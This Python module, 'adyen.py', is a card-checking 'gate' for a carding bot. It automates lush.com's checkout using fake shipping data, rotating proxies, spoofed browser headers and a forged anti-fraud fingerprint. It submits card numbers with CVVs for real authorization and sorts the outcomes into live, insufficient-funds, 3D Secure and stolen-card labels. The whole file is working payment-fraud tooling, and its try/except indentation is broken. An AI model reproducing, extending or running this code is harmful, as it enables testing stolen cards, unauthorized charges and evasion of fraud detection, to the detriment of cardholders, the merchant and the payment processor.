"""
adyen.py — Adyen Gateway (lush.com) using initialize-transaction endpoint
يطبع الخطوات ويعيد (status, message, success)
"""
import requests
import json
import urllib3
import os
import base64
import pytz
import time
from datetime import datetime
from cryptography.hazmat.backends import default_backend
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.asymmetric import padding, rsa
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

urllib3.disable_warnings()

PUBLIC_KEY = (
    "10001|BAC4B89E057DFB9686E438E8EB83B7FB554E1B7BDEF9308EB3B878D7896197C7"
    "D0BDA57ED85298760E6C47741E21A510732F2537F89E8AD99CDBCB9132B704FDB8D1D"
    "5432B14AAD24E342CEBB0C23D8A268CBFAAEB6FDAEB5CD3C3184089087B576417C807"
    "464B56534101C0CE9F72ADD1A8BE3608D3BC1203AF2800113679BCC1CE156CF9835EA8"
    "C01B33F9C7838002AFE753AD1DE51D1B5B304EAF68DF5C707E831876E9A5D094DF242B"
    "80110EFB923C4807FB4BBF2026A09ABEB6AFE885E22E066AE7931B5EE62AF97D7C69F"
    "B539F2A72624ECECECFEEE2008FD2C77C3CAF5E017493F97D43305971891F12A709C02"
    "3EE2A6910DF94D2D94B3BF25418A50D"
)
VARIANT_ID = "UHJvZHVjdFZhcmlhbnQ6NTYxNTM="
DELIVERY_ID = "U2hpcHBpbmdNZXRob2Q6ODAz"
FIXED_PRICE = "13.00"
USER_AGENT = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/148.0.0.0 Safari/537.36"
)

class Encryptor:
    def __init__(self, key: str):
        self.key = key
        self.version = '1'
    def encrypt_fields(self, data: dict) -> dict:
        result = {}
        for field, value in data.items():
            if value:
                payload = {
                    field: str(value).strip(),
                    "generationtime": datetime.now(pytz.timezone("UTC")).strftime("%Y-%m-%dT%H:%M:%S.000Z")
                }
                result[field] = self._encrypt(payload)
        return result
    def _encrypt(self, payload: dict) -> str:
        header = {"alg": "RSA-OAEP", "enc": "A256GCM", "version": self.version}
        enc_hdr = base64.urlsafe_b64encode(
            json.dumps(header, sort_keys=True, separators=(',', ':')).encode()
        ).rstrip(b'=').decode('ascii')

        aes_key = AESGCM.generate_key(bit_length=256)
        parts = self.key.split("|")
        rsa_pub = rsa.RSAPublicNumbers(int(parts[0], 16), int(parts[1], 16)).public_key(default_backend())
        enc_key = rsa_pub.encrypt(
            aes_key,
            padding.OAEP(
                mgf=padding.MGF1(algorithm=hashes.SHA1()),
                algorithm=hashes.SHA1(),
                label=None
            )
        )
        nonce = os.urandom(12)
        cipher = AESGCM(aes_key)
        ciphertext = cipher.encrypt(
            nonce,
            json.dumps(payload, sort_keys=True, separators=(',', ':')).encode(),
            enc_hdr.encode('ascii')
        )
        enc_data, auth_tag = ciphertext[:-16], ciphertext[-16:]
        def b64url(x):
            return base64.urlsafe_b64encode(x).rstrip(b'=').decode('ascii')
        return '.'.join([enc_hdr, b64url(enc_key), b64url(nonce), b64url(enc_data), b64url(auth_tag)])

def adyen_check(card: str, proxy=None) -> tuple:
    parts = card.split("|")
    if len(parts) != 4:
        return ("Error", "Invalid format: number|month|year|cvv", False)

    cc, mm, yy, cvv = [p.strip() for p in parts]
    if len(yy) == 2:
        yy = "20" + yy

    from gates.luma import create_session_with_proxy, get_available_proxy, release_proxy
    
    # نستخدم بروكسيات IP فقط لبوابة Adyen بناءً على طلب المستخدم لضمان الاستقرار
    current_proxy = get_available_proxy(ip_only=True) if proxy is None else proxy
    
    for attempt in range(3):
        try:
            session = create_session_with_proxy(current_proxy)

            # headers
            basket_headers = {
                "User-Agent": USER_AGENT,
                "Accept-Encoding": "gzip, deflate, br, zstd",
                "Content-Type": "text/plain;charset=UTF-8",
                "sec-ch-ua-platform": '"Windows"',
                "accept-language": "tr-TR,tr;q=0.9",
                "origin": "https://www.lush.com",
                "referer": "https://www.lush.com/us/en_us/p/turtley-awesome-lokta-paper"
            }

            checkout_headers = {
                "User-Agent": USER_AGENT,
                "Accept-Encoding": "gzip, deflate, br, zstd",
                "Content-Type": "application/json",
                "x-lush-client-version": "5.7.6",
                "x-lush-client-name": "WEB",
                "accept-language": "tr-TR,tr;q=0.9",
                "origin": "https://checkout.lush.com",
                "referer": "https://checkout.lush.com/us/en_us"
            }

            r = session.post(
                "https://www.lush.com/api/basket/create",
                json={
                    "channel": "us",
                    "language": "EN_US",
                    "quantity": 1,
                    "variantId": VARIANT_ID,
                    "line": {}
                },
                headers=basket_headers,
                verify=False,
                timeout=30
            )
            if r.status_code == 403:
                if current_proxy: release_proxy(current_proxy)
                current_proxy = get_available_proxy(ip_only=True)
                time.sleep(1)
                continue
            checkout_id = r.json()["checkoutId"]

            shipping_mutation = [{
                "operationName": "checkoutShippingAddressUpdate",
                "variables": {
                    "languageCode": "EN_US",
                    "channelAddress": {"country": "US"},
                    "id": checkout_id,
                    "shippingAddress": {
                        "city": "New York",
                        "companyName": "",
                        "country": "US",
                        "countryArea": "NY",
                        "firstName": "John",
                        "lastName": "Smith",
                        "phone": "+15592129924",
                        "postalCode": "10001",
                        "streetAddress1": "123 Main St",
                        "streetAddress2": ""
                    }
                },
                "query": "mutation checkoutShippingAddressUpdate($id:ID!,$shippingAddress:AddressInput!,$languageCode:LanguageCodeEnum!,$channelAddress:AddressInput!){checkoutShippingAddressUpdate(id:$id,shippingAddress:$shippingAddress){checkout{id totalPrice{gross{amount currency}}}errors{message field}}}"
            }]
            session.post("https://checkout.lush.com/api/wyvern", json=shipping_mutation, headers=checkout_headers, verify=False, timeout=30)

            delivery_mutation = [{
                "operationName": "checkoutDeliveryMethodUpdate",
                "variables": {
                    "languageCode": "EN_US",
                    "channelAddress": {"country": "US"},
                    "id": checkout_id,
                    "deliveryMethodId": DELIVERY_ID
                },
                "query": "mutation checkoutDeliveryMethodUpdate($id:ID!,$deliveryMethodId:ID,$languageCode:LanguageCodeEnum!,$channelAddress:AddressInput!){checkoutDeliveryMethodUpdate(id:$id,deliveryMethodId:$deliveryMethodId){checkout{id totalPrice{gross{amount currency}}}errors{message}}}"
            }]
            session.post("https://checkout.lush.com/api/wyvern", json=delivery_mutation, headers=checkout_headers, verify=False, timeout=30)

            encryptor = Encryptor(PUBLIC_KEY)
            encrypted = encryptor.encrypt_fields({
                "number": cc,
                "expiryMonth": mm,
                "expiryYear": yy,
                "cvc": cvv
            })
            if cc.startswith("4"):
                brand = "visa"
            elif cc.startswith("5") or cc.startswith("2"):
                brand = "mc"
            elif cc.startswith("3"):
                brand = "amex"
            elif cc.startswith("6"):
                brand = "discover"
            else:
                brand = "visa"

            payment_payload = {
                "id": checkout_id,
                "data": {
                    "riskData": {
                        "clientData": "eyJ2ZXJzaW9uIjoiMS4wLjAiLCJkZXZpY2VGaW5nZXJwcmludCI6IkRwcXdVNHpFZE4wMDUwMDAwMDAwMDAwMDAweFpYZHVlSW94VzAwNDMwMDY0OTZjVkI5NGlLekJHa05xbFVXQkNhZEJpeDdSWDNhejgwMDJ2M1lkak5QRDRXMDAwMDBxWmtURTAwMDAwYjRZMjZGZ1JVRDUwR05RMHI4U2I6NDAiLCJwZXJzaXN0ZW50Q29va2llIjpbIl9ycF91aWQ9YTZhYjgwNTAtOGU1Zi0xMDY5LTBjZTUtOGNmMmRmNWU4NDNmIl0sImNvbXBvbmVudHMiOnsidXNlckFnZW50IjoiMjQ2Mzg3MGIyNmU2OWE1YmRhMzY2Y2U2NTc0YjFjODgiLCJ3ZWJkcml2ZXIiOjAsImxhbmd1YWdlIjoidHItVFIiLCJjb2xvckRlcHRoIjozMiwiZGV2aWNlTWVtb3J5IjoxNiwicGl4ZWxSYXRpbyI6MS4yNSwiaGFyZHdhcmVDb25jdXJyZW5jeSI6MTIsInNjcmVlbldpZHRoIjo4NjQsInNjcmVlbkhlaWdodCI6MTUzNiwiYXZhaWxhYmxlU2NyZWVuV2lkdGgiOjgxNiwiYXZhaWxhYmxlU2NyZWVuSGVpZ2h0IjoxNTM2LCJ0aW1lem9uZU9mZnNldCI6LTE4MCwidGltZXpvbmUiOiJFdXJvcGUvSXN0YW5idWwiLCJzZXNzaW9uU3RvcmFnZSI6MSwibG9jYWxTdG9yYWdlIjoxLCJpbmRleGVkRGIiOjEsImFkZEJlaGF2aW9yIjowLCJvcGVuRGF0YWJhc2UiOjAsInBsYXRmb3JtIjoiV2luMzIiLCJwbHVnaW5zIjoiMjljZjcxZTNkODFkNzRkNDNhNWIwZWI3OTQwNWJhODciLCJjYW52YXMiOiJiNTVlNWQ3YmExMTk4MmM1ZDc4MjdmMzY5ZTliMjI1NyIsIndlYmdsIjoiM2ZmYzM4NTAwNDkzZGYzNjJjZTkxODFjODJlZGEzYmYiLCJ3ZWJnbFZlbmRvckFuZFJlbmRlcmVyIjoiR29vZ2xlIEluYy4gKEludGVsKX5BTkdMRSAoSW50ZWwsIEludGVsKFIpIFVIRCBHcmFwaGljcyAoMHgwMDAwQTdBOCkgRGlyZWN0M0QxMSB2c181XzAgcHNfNV8wLCBEM0QxMSkiLCJhZEJsb2NrIjowLCJoYXNMaWVkTGFuZ3VhZ2VzIjowLCJoYXNMaWVkUmVzb2x1dGlvbiI6MCwiaGFzTGllZE9zIjowLCJoYXNMaWVkQnJvd3NlciI6MCwiZm9udHMiOiI0MWMzN2VlN2EyNzE1MmVkOGZhNGIzZTZmMjM0OGIxYiIsImF1ZGlvIjoiOTAyZjBmZTk4NzE5Yjc3OWVhMzdmMjc1MjhkZmIwYWEiLCJlbnVtZXJhdGVEZXZpY2VzIjoiNWYzZmRhZjQ3NDNlYWE3MDdjYTZiN2RhNjU2MDM4OTIiLCJ2aXNpdGVkUGFnZXMiOltdLCJiYXR0ZXJ5SW5mbyI6eyJiYXR0ZXJ5TGV2ZWwiOjEwMCwiYmF0dGVyeUNoYXJnaW5nIjp0cnVlfSwiYm90RGV0ZWN0b3JzIjp0cnVlLCJoZWFkbGVzc0Jyb3dzZXIiOmZhbHNlLCJub0xhbmd1YWdlcyI6ZmFsc2UsImluY29uc2lzdGVudEV2YWwiOmZhbHNlLCJpbmNvbnNpc3RlbnRQZXJtaXNzaW9ucyI6ZmFsc2UsImRvbU1hbmlwdWxhdGlvbiI6ZmFsc2UsImFwcFZlcnNpb25TdXNwaWNpb3VzIjpmYWxzZSwiZnVuY3Rpb25CaW5kU3VzcGljaW91cyI6dHJ1ZSwiYm90SW5Vc2VyQWdlbnQiOmZhbHNlLCJ3aW5kb3dTaXplU3VzcGljaW91cyI6ZmFsc2UsImJvdEluV2luZG93RXh0ZXJuYWwiOmZhbHNlLCJ3ZWJHTCI6ZmFsc2V9fX0="
                },
                "paymentMethod": {
                    "type": "scheme",
                    "holderName": "John Smith",
                    "encryptedCardNumber": encrypted["number"],
                    "encryptedExpiryMonth": encrypted["expiryMonth"],
                    "encryptedExpiryYear": encrypted["expiryYear"],
                    "encryptedSecurityCode": encrypted["cvc"],
                    "brand": brand,
                    "checkoutAttemptId": "fetch-checkoutAttemptId-failed"
                },
                "browserInfo": {
                    "acceptHeader": "*/*",
                    "colorDepth": 32,
                    "language": "tr-TR",
                    "javaEnabled": False,
                    "screenHeight": 864,
                    "screenWidth": 1536,
                    "userAgent": USER_AGENT,
                    "timeZoneOffset": -180
                },
                "origin": "https://checkout.lush.com",
                "clientStateDataIndicator": True,
                "returnUrl": f"https://checkout.lush.com/us/en_us/receipt?checkout={checkout_id}"
            },
            "amount": float(FIXED_PRICE),
            "action": "AUTHORIZATION"
        }

        resp = session.post(
            "https://checkout.lush.com/api/checkout/initialize-transaction",
            json=payment_payload,
            headers=checkout_headers,
            verify=False,
            timeout=30
        )
        
        if resp.status_code == 403:
            if current_proxy: release_proxy(current_proxy)
            current_proxy = get_available_proxy(ip_only=True)
            time.sleep(1)
            continue
            
        data = resp.json()
        break # Success, exit loop
        
        except Exception as e:
            if any(err in str(e).lower() for err in ['timeout', 'connection', 'proxy', '403']):
                if current_proxy: release_proxy(current_proxy)
                current_proxy = get_available_proxy(ip_only=True)
                time.sleep(1)
                continue
            return ("Error", f"Payment request failed: {str(e)[:60]}", False)
    else:
        return ("Error", "Max retries exceeded", False)

    try:
        transaction_init = data.get("data", {}).get("transactionInitialize", {})
        transaction_event = transaction_init.get("transactionEvent", {})
        payment_response = transaction_init.get("data", {}).get("paymentResponse", {})

        result_code = payment_response.get("resultCode", "Unknown")
        refusal_reason = payment_response.get("refusalReason", "")
        refusal_code = payment_response.get("refusalReasonCode", "")
        if result_code == "Unknown":
            errors = transaction_init.get("data", {}).get("errors", [])
            if errors:
                result_code = errors[0].get("code", "Unknown")
                refusal_reason = errors[0].get("message", "Unknown error")
                refusal_code = errors[0].get("details", {}).get("errorCode", "")

        success = (transaction_event.get("type") != "AUTHORIZATION_FAILURE") and (result_code in ["Authorised", "Received"])

        if success:
            msg = f"Charge - {result_code}"
            return ("Charge", msg, True)
        
        # Comprehensive response mapping
        refusal_reason_upper = refusal_reason.upper()
        
        if any(x in refusal_reason_upper for x in ["NOT ENOUGH BALANCE", "INSUFFICIENT", "LACK OF FUNDS"]) or refusal_code == "6":
            return ("Approved", "Approved - Not Enough Balance", True)
        
        elif any(x in refusal_reason_upper for x in ["3D", "SECURE", "CHALLENGE", "VERIFY", "IDENTIFY"]) or result_code in ["RedirectShopper", "IdentifyShopper", "ChallengeShopper"]:
            return ("3D Secure Required", refusal_reason or result_code, True)
            
        elif any(x in refusal_reason_upper for x in ["CVC", "CVV", "SECURITY CODE"]) and any(x in refusal_reason_upper for x in ["WRONG", "INVALID", "INCORRECT"]):
            return ("Declined", "Incorrect CVV", False)
            
        elif any(x in refusal_reason_upper for x in ["EXPIRED", "EXPIRY"]):
            return ("Declined", "Expired Card", False)
            
        elif any(x in refusal_reason_upper for x in ["PICKUP", "STOLEN", "LOST", "RESTRICTED"]):
            return ("Declined", "Stolen/Restricted Card", False)
            
        elif any(x in refusal_reason_upper for x in ["FRAUD", "RISK", "BLOCK"]):
            return ("Declined", "Refused-Fraud", False)
            
        elif any(x in refusal_reason_upper for x in ["TRANSACTION NOT PERMITTED", "NOT ALLOWED", "INVALID TRANSACTION"]):
            return ("Declined", "Transaction Not Allowed", False)
            
        else:
            return ("Declined", f"{result_code} - {refusal_reason}", False)
            
    except Exception as e:
        return ("Error", f"Parse failed: {str(e)[:60]}", False)

def mejoradyen(ccx, proxy=None):
    """
    Function to integrate with the bot's system.
    Returns a dictionary compatible with the bot's checkers.
    """
    status_tuple = adyen_check(ccx, proxy)
    status_str, message, success = status_tuple
    
    result_type = "DECLINED"
    if status_str == "Charge":
        result_type = "CHARGE"
    elif status_str == "Approved":
        result_type = "INSUFFICIENT_FUNDS"
    elif status_str == "3D Secure Required":
        result_type = "OTP"
    elif status_str == "Error":
        result_type = "ERROR"
        
    from gates.luma import get_proxy_display_name
    return {
        "status": "approved" if success else "declined",
        "message": message,
        "result_type": result_type,
        "card_info": {},
        "proxy_ip": get_proxy_display_name(proxy) if proxy else "Direct"
    }
